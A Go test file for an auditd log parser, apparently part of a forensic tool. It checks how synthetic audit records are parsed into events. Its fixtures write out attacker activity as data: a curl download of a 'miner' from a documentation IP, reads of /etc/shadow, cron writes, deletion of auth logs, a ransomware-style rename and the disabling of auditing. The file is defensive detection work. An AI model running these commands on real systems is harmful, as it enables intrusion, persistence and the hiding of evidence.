package source

import (
	"encoding/hex"
	"fmt"
	"io"
	"strings"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

func hx(s string) string { return strings.ToUpper(hex.EncodeToString([]byte(s))) }

func stamp(serial int) string { return fmt.Sprintf("msg=audit(1772330584.123:%d):", serial) }

// sys writes a SYSCALL record.
func sys(serial int, rest string) string {
	return fmt.Sprintf("type=SYSCALL %s %s items=1 ppid=1200 pid=1301 auid=1001 uid=1001 gid=1001 euid=1001 tty=pts0 ses=3 comm=\"sh\" exe=\"/usr/bin/sh\" key=\"watch\"", stamp(serial), rest)
}

func rec(typ string, serial int, rest string) string {
	return fmt.Sprintf("type=%s %s %s", typ, stamp(serial), rest)
}

func one(t *testing.T, in string) event.Event {
	t.Helper()
	evs, st := parseWith(t, "auditd", Meta{Host: "web1"}, in)
	if len(evs) != 1 {
		t.Fatalf("want 1 event, got %d (stats %+v)", len(evs), st)
	}
	return evs[0]
}

func TestAuditExecWithHexArguments(t *testing.T) {
	in := strings.Join([]string{
		sys(10, `arch=c000003e syscall=59 success=yes exit=0 a0=55d0 a1=55d1`),
		rec("EXECVE", 10, fmt.Sprintf(`argc=5 a0="curl" a1="-o" a2="/tmp/.x/miner" a3=%s a4="http://203.0.113.9/a"`, hx("two words"))),
		rec("CWD", 10, `cwd="/home/deploy"`),
		rec("PATH", 10, `item=0 name="/usr/bin/curl" inode=1 dev=fd:00 mode=0100755 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL`),
		rec("PROCTITLE", 10, "proctitle="+hx("curl\x00-o\x00/tmp/.x/miner")),
		rec("EOE", 10, ""),
	}, "\n")
	e := one(t, in)
	if e.Kind != event.Exec || e.PID != 1301 || e.PPID != 1200 || e.UID != "1001" || e.AUID != "1001" ||
		e.Exe != "/usr/bin/sh" || e.Attr("cwd") != "/home/deploy" || e.Attr("ses") != "3" || e.Outcome != "success" {
		t.Fatalf("%+v", e)
	}
	if e.Cmd != "curl -o /tmp/.x/miner 'two words' http://203.0.113.9/a" {
		t.Fatalf("command %q", e.Cmd)
	}
	if !e.Time.Equal(time.Unix(1772330584, 123000000).UTC()) || e.Host != "web1" || e.Raw.Line != 1 || strings.Count(e.Raw.Text, "\n") != 4 {
		t.Fatalf("time %v host %q raw lines %d", e.Time, e.Host, strings.Count(e.Raw.Text, "\n")+1)
	}
}

func TestAuditExecFallsBackToProctitle(t *testing.T) {
	in := sys(11, `arch=c000003e syscall=59 success=yes exit=0`) + "\n" +
		rec("PROCTITLE", 11, "proctitle="+hx("/bin/sh\x00-c\x00id")) + "\n"
	if e := one(t, in); e.Cmd != "/bin/sh -c id" {
		t.Fatalf("%q", e.Cmd)
	}
}

func TestAuditFileOperations(t *testing.T) {
	cases := []struct {
		name string
		in   string
		kind event.Kind
		path string
	}{
		{"create", sys(20, `arch=c000003e syscall=257 success=yes a0=ffffff9c a1=1 a2=241 a3=1b6`) + "\n" +
			rec("CWD", 20, `cwd="/tmp"`) + "\n" +
			rec("PATH", 20, `item=0 name="/tmp/" nametype=PARENT`) + "\n" +
			rec("PATH", 20, `item=1 name="dropper" nametype=CREATE`), event.FileCreate, "/tmp/dropper"},
		{"write", sys(21, `arch=c000003e syscall=257 success=yes a0=ffffff9c a1=0 a2=441 a3=0`) + "\n" +
			rec("PATH", 21, `item=0 name="/etc/cron.d/x" nametype=NORMAL`), event.FileWrite, "/etc/cron.d/x"},
		{"read", sys(22, `arch=c000003e syscall=2 success=yes a0=1 a1=0 a2=0`) + "\n" +
			rec("PATH", 22, `item=0 name="/etc/shadow" nametype=NORMAL`), event.FileRead, "/etc/shadow"},
		{"delete", sys(23, `arch=c000003e syscall=87 success=yes a0=1`) + "\n" +
			rec("PATH", 23, `item=0 name="/var/log/" nametype=PARENT`) + "\n" +
			rec("PATH", 23, `item=1 name="/var/log/auth.log" nametype=DELETE`), event.FileDelete, "/var/log/auth.log"},
		{"unlinkat", sys(24, `arch=c000003e syscall=263 success=yes a0=ffffff9c`) + "\n" +
			rec("PATH", 24, `item=0 name="/tmp/x" nametype=DELETE`), event.FileDelete, "/tmp/x"},
		{"truncate", sys(25, `arch=c000003e syscall=76 success=yes a0=1`) + "\n" +
			rec("PATH", 25, `item=0 name="/var/log/wtmp" nametype=NORMAL`), event.FileWrite, "/var/log/wtmp"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if e := one(t, c.in); e.Kind != c.kind || e.Path != c.path {
				t.Fatalf("%+v", e)
			}
		})
	}
}

func TestAuditRenameAndChmod(t *testing.T) {
	in := sys(30, `arch=c000003e syscall=316 success=yes a0=ffffff9c`) + "\n" +
		rec("CWD", 30, `cwd="/srv/data"`) + "\n" +
		rec("PATH", 30, `item=0 name="/srv/data/" nametype=PARENT`) + "\n" +
		rec("PATH", 30, `item=1 name="/srv/data/" nametype=PARENT`) + "\n" +
		rec("PATH", 30, `item=2 name="report.docx" nametype=DELETE`) + "\n" +
		rec("PATH", 30, `item=3 name="report.docx.locked" nametype=CREATE`)
	if e := one(t, in); e.Kind != event.FileRename || e.Path != "/srv/data/report.docx" || e.NewPath != "/srv/data/report.docx.locked" {
		t.Fatalf("%+v", e)
	}
	chmod := sys(31, `arch=c000003e syscall=268 success=yes a0=ffffff9c a1=1 a2=1ed`) + "\n" +
		rec("PATH", 31, `item=0 name="/tmp/.x/miner" nametype=NORMAL`)
	if e := one(t, chmod); e.Kind != event.FileChmod || e.Attr("mode") != "0755" || e.Path != "/tmp/.x/miner" {
		t.Fatalf("%+v", e)
	}
}

func TestAuditConnect(t *testing.T) {
	v4 := "0200" + "01BB" + "CB007109" + "0000000000000000"
	e := one(t, sys(40, `arch=c000003e syscall=42 success=yes a0=3`)+"\n"+rec("SOCKADDR", 40, "saddr="+v4))
	if e.Kind != event.NetConn || e.DstIP != "203.0.113.9" || e.DstPort != 443 {
		t.Fatalf("%+v", e)
	}
	v6 := "0A00" + "0050" + "00000000" + "20010DB8000000000000000000000001" + "00000000"
	e = one(t, sys(41, `arch=c000003e syscall=42 success=yes a0=3`)+"\n"+rec("SOCKADDR", 41, "saddr="+v6))
	if e.DstIP != "2001:db8::1" || e.DstPort != 80 {
		t.Fatalf("%+v", e)
	}
	unix := "0100" + hx("/run/x")
	evs, st := parseWith(t, "auditd", Meta{}, sys(42, `arch=c000003e syscall=42 success=yes`)+"\n"+rec("SOCKADDR", 42, "saddr="+unix)+"\n")
	if len(evs) != 0 || st.Ignored != 2 {
		t.Fatalf("a unix socket is not a network connection: %d events, %+v", len(evs), st)
	}
}

func TestAuditArm64Syscalls(t *testing.T) {
	e := one(t, sys(50, `arch=c00000b7 syscall=221 success=yes`)+"\n"+rec("EXECVE", 50, `argc=1 a0="/bin/ls"`))
	if e.Kind != event.Exec || e.Cmd != "/bin/ls" {
		t.Fatalf("%+v", e)
	}
	e = one(t, sys(51, `arch=c00000b7 syscall=35 success=yes`)+"\n"+rec("PATH", 51, `item=0 name="/tmp/x" nametype=DELETE`))
	if e.Kind != event.FileDelete {
		t.Fatalf("%+v", e)
	}
	// 59 is execve only on x86_64; on arm64 it is not a syscall this parser knows.
	if evs, _ := parseWith(t, "auditd", Meta{}, sys(52, `arch=c00000b7 syscall=59 success=yes`)+"\n"); len(evs) != 0 {
		t.Fatal("a number from the wrong table was read")
	}
	// ausearch -i writes names instead of numbers.
	e = one(t, sys(53, `arch=x86_64 syscall=execve success=yes`)+"\n"+rec("EXECVE", 53, `argc=1 a0="id"`))
	if e.Kind != event.Exec {
		t.Fatalf("%+v", e)
	}
}

func TestAuditLoginRecords(t *testing.T) {
	fail := rec("USER_AUTH", 60, `pid=900 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:authentication acct="admin" exe="/usr/sbin/sshd" hostname=192.0.2.10 addr=192.0.2.10 terminal=ssh res=failed'`)
	e := one(t, fail)
	if e.Kind != event.AuthFail || e.User != "admin" || e.SrcIP != "192.0.2.10" || e.Attr("service") != "sshd" || e.AUID != "" || e.Outcome != "failure" ||
		e.UID != "" || e.Attr("caller_uid") != "0" {
		t.Fatalf("%+v", e)
	}
	ok := rec("USER_AUTH", 61, `pid=901 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:authentication acct="alice" exe="/usr/sbin/sshd" hostname=? addr=198.51.100.7 terminal=ssh res=success'`)
	if e := one(t, ok); e.Kind != event.AuthOK || e.User != "alice" || e.SrcIP != "198.51.100.7" {
		t.Fatalf("%+v", e)
	}
	open := rec("USER_START", 62, `pid=901 uid=0 auid=1001 ses=7 msg='op=PAM:session_open acct="alice" exe="/usr/sbin/sshd" hostname=? addr=198.51.100.7 terminal=ssh res=success'`)
	if e := one(t, open); e.Kind != event.SessionOpen || e.Attr("ses") != "7" || e.AUID != "1001" {
		t.Fatalf("%+v", e)
	}
	closeRec := rec("USER_END", 63, `pid=901 uid=0 auid=1001 ses=7 msg='op=PAM:session_close acct="alice" exe="/usr/sbin/sshd" hostname=? addr=198.51.100.7 terminal=ssh res=success'`)
	if e := one(t, closeRec); e.Kind != event.SessionClose {
		t.Fatalf("%+v", e)
	}
	if evs, _ := parseWith(t, "auditd", Meta{}, rec("USER_LOGIN", 64, `pid=901 uid=0 auid=1001 ses=7 msg='op=login acct="alice" exe="/usr/sbin/sshd" res=success'`)+"\n"); len(evs) != 0 {
		t.Fatal("USER_LOGIN adds nothing the other login records do not")
	}
}

func TestAuditSudoAccountsAndTampering(t *testing.T) {
	e := one(t, rec("USER_CMD", 70, fmt.Sprintf(`pid=1400 uid=1001 auid=1001 ses=3 msg='cwd="/home/alice" cmd=%s terminal=pts/0 res=success'`, hx("apt update"))))
	if e.Kind != event.Sudo || e.Cmd != "apt update" || e.AUID != "1001" || e.Attr("cwd") != "/home/alice" {
		t.Fatalf("%+v", e)
	}
	e = one(t, rec("ADD_USER", 71, `pid=1500 uid=0 auid=1001 ses=3 msg='op=adding user acct="eve" exe="/usr/sbin/useradd" hostname=? addr=? terminal=pts/0 res=success'`))
	if e.Kind != event.AccountCreate || e.User != "eve" {
		t.Fatalf("%+v", e)
	}
	e = one(t, rec("CONFIG_CHANGE", 72, `op=set audit_enabled=0 old=1 auid=1001 ses=3 res=1`))
	if e.Kind != event.LogTamper || e.Attr("what") != "auditing disabled" {
		t.Fatalf("%+v", e)
	}
	if evs, _ := parseWith(t, "auditd", Meta{}, rec("CONFIG_CHANGE", 73, `op=add_rule key="x" list=4 res=1`)+"\n"); len(evs) != 0 {
		t.Fatal("adding a rule is not tampering")
	}
	e = one(t, rec("SERVICE_STOP", 74, `pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=auditd comm="systemd" exe="/usr/lib/systemd/systemd" hostname=? addr=? terminal=? res=success'`))
	if e.Kind != event.LogTamper || e.Attr("unit") != "auditd" {
		t.Fatalf("%+v", e)
	}
	e = one(t, rec("SERVICE_START", 75, `pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=nginx comm="systemd" exe="/usr/lib/systemd/systemd" res=success'`))
	if e.Kind != event.ServiceChange || e.Attr("action") != "started" {
		t.Fatalf("%+v", e)
	}
}

func TestAuditEnrichedAndNodePrefix(t *testing.T) {
	line := "node=db1 " + sys(80, `arch=c000003e syscall=59 success=yes`) + "\x1dARCH=x86_64 SYSCALL=execve AUID=alice UID=deploy GID=deploy EUID=root"
	evs, _ := parseWith(t, "auditd", Meta{Host: "file-host"}, line+"\n"+"node=db1 "+rec("EXECVE", 80, `argc=1 a0="id"`)+"\n")
	if len(evs) != 1 {
		t.Fatalf("%d events", len(evs))
	}
	if e := evs[0]; e.Host != "db1" || e.AUID != "alice" || e.User != "root" || e.UID != "1001" {
		t.Fatalf("%+v", e)
	}
}

func TestAuditInterleavedSerialsAndMissingEOE(t *testing.T) {
	in := strings.Join([]string{
		sys(90, `arch=c000003e syscall=87 success=yes`),
		sys(91, `arch=c000003e syscall=87 success=yes`),
		rec("PATH", 90, `item=0 name="/tmp/a" nametype=DELETE`),
		rec("PATH", 91, `item=0 name="/tmp/b" nametype=DELETE`),
		rec("EOE", 90, ""),
	}, "\n")
	evs, st := parseWith(t, "auditd", Meta{}, in)
	if len(evs) != 2 || st.Events != 2 {
		t.Fatalf("%d events, %+v", len(evs), st)
	}
	paths := map[string]bool{evs[0].Path: true, evs[1].Path: true}
	if !paths["/tmp/a"] || !paths["/tmp/b"] {
		t.Fatalf("%v", paths)
	}
}

func TestAuditQuotedValuesCannotInjectFields(t *testing.T) {
	in := `type=SYSCALL msg=audit(1772330584.123:100): arch=c000003e syscall=59 success=yes pid=5 auid=1001 uid=1001 comm="evil auid=0 uid=0" exe="/tmp/x uid=0"` + "\n" +
		rec("EXECVE", 100, `argc=1 a0="x"`) + "\n"
	e := one(t, in)
	if e.AUID != "1001" || e.UID != "1001" || e.Attr("comm") != "evil auid=0 uid=0" || e.Exe != "/tmp/x uid=0" {
		t.Fatalf("%+v", e)
	}
	// The first occurrence of a key wins, so a later copy cannot replace it.
	dup := `type=SYSCALL msg=audit(1772330584.123:101): arch=c000003e syscall=59 success=yes pid=5 auid=1001 uid=1001 auid=0`
	if e := one(t, dup+"\n"+rec("EXECVE", 101, `argc=1 a0="x"`)); e.AUID != "1001" {
		t.Fatalf("auid %q", e.AUID)
	}
}

func TestAuditBadInputIsCountedNotLost(t *testing.T) {
	in := strings.Join([]string{
		"garbage",
		"type=SYSCALL msg=audit(notatime:1): x=y",
		"type=SYSCALL msg=audit(1772330584.123:1 broken",
		sys(110, `arch=c000003e syscall=59 success=yes`),
		strings.Repeat("a", MaxLine+10),
	}, "\n")
	evs, st := parseWith(t, "auditd", Meta{}, in)
	if len(evs) != 1 || st.Skipped != 4 || st.TooLong != 1 || len(st.Examples) != 4 {
		t.Fatalf("%d events, %+v", len(evs), st)
	}
}

func TestAuditManyOpenGroupsAreBounded(t *testing.T) {
	var b strings.Builder
	for i := 0; i < 3*maxOpenSet; i++ {
		b.WriteString(sys(1000+i, `arch=c000003e syscall=87 success=yes`) + "\n")
		b.WriteString(rec("PATH", 1000+i, `item=0 name="/tmp/x" nametype=DELETE`) + "\n")
	}
	evs, st := parseWith(t, "auditd", Meta{}, b.String())
	if len(evs) != 3*maxOpenSet || st.Events != 3*maxOpenSet {
		t.Fatalf("%d events", len(evs))
	}
}

func TestDetectsAuditd(t *testing.T) {
	line := sys(1, `arch=c000003e syscall=59`) + "\n"
	if name, err := Detect([]byte(line)); err != nil || name != "auditd" {
		t.Fatalf("%q %v", name, err)
	}
	if name, err := Detect([]byte("node=h " + line)); err != nil || name != "auditd" {
		t.Fatalf("%q %v", name, err)
	}
}

func TestAuditWriteIntentFromFlags(t *testing.T) {
	for flags, want := range map[string]event.Kind{"0": event.FileRead, "1": event.FileWrite, "2": event.FileWrite, "200": event.FileWrite, "400": event.FileWrite} {
		in := sys(26, `arch=c000003e syscall=257 success=yes a0=ffffff9c a1=0 a2=`+flags) + "\n" + rec("PATH", 26, `item=0 name="/srv/f" nametype=NORMAL`)
		if e := one(t, in); e.Kind != want {
			t.Errorf("flags %s: %s, want %s", flags, e.Kind, want)
		}
	}
	// open(2) keeps its flags in the second argument.
	in := sys(27, `arch=c000003e syscall=2 success=yes a0=0 a1=1`) + "\n" + rec("PATH", 27, `item=0 name="/srv/f" nametype=NORMAL`)
	if e := one(t, in); e.Kind != event.FileWrite {
		t.Errorf("open: %s", e.Kind)
	}
}

func TestAuditFailedSyscallIsAFailure(t *testing.T) {
	in := sys(28, `arch=c000003e syscall=2 success=no a0=0 a1=0`) + "\n" + rec("PATH", 28, `item=0 name="/etc/shadow" nametype=UNKNOWN`)
	if e := one(t, in); e.Outcome != "failure" || e.Path != "/etc/shadow" {
		t.Fatalf("%+v", e)
	}
}

func TestAuditQuotedTextIsNotDecodedAsHex(t *testing.T) {
	in := `type=SYSCALL msg=audit(1772330584.123:29): arch=c000003e syscall=59 success=yes pid=5 comm="DEADBEEF" exe="/bin/ABCD"` + "\n" +
		rec("EXECVE", 29, `argc=2 a0="4142" a1=4142`) + "\n"
	e := one(t, in)
	if e.Attr("comm") != "DEADBEEF" || e.Exe != "/bin/ABCD" || e.Cmd != "4142 AB" {
		t.Fatalf("%+v", e)
	}
}

func TestAuditArgumentCountIsBoundedByWhatIsThere(t *testing.T) {
	in := sys(30, `arch=c000003e syscall=59 success=yes`) + "\n" + rec("EXECVE", 30, `argc=99999999 a0="x" a1="y"`) + "\n"
	if e := one(t, in); e.Cmd != "x y" {
		t.Fatalf("%q", e.Cmd)
	}
}

// countingReader tells how much of the input has been read.
type countingReader struct {
	r io.Reader
	n int
}

func (c *countingReader) Read(p []byte) (int, error) {
	n, err := c.r.Read(p)
	c.n += n
	return n, err
}

func TestAuditOldGroupsAreFlushedWhileReading(t *testing.T) {
	var b strings.Builder
	for i := 0; i < 3*maxOpenSet; i++ {
		b.WriteString(sys(5000+i, `arch=c000003e syscall=87 success=yes`) + "\n")
		b.WriteString(rec("PATH", 5000+i, `item=0 name="/tmp/x" nametype=DELETE`) + "\n")
	}
	in := b.String()
	cr := &countingReader{r: strings.NewReader(in)}
	p, _ := Get("auditd")
	firstAt := -1
	_, err := p.Parse(cr, Meta{Label: "a", Digest: "d", Year: 2026}, func(event.Event) error {
		if firstAt < 0 {
			firstAt = cr.n
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if firstAt < 0 || firstAt > len(in)*2/3 {
		t.Fatalf("no group was flushed until %d of %d bytes were read: memory is not bounded", firstAt, len(in))
	}
}
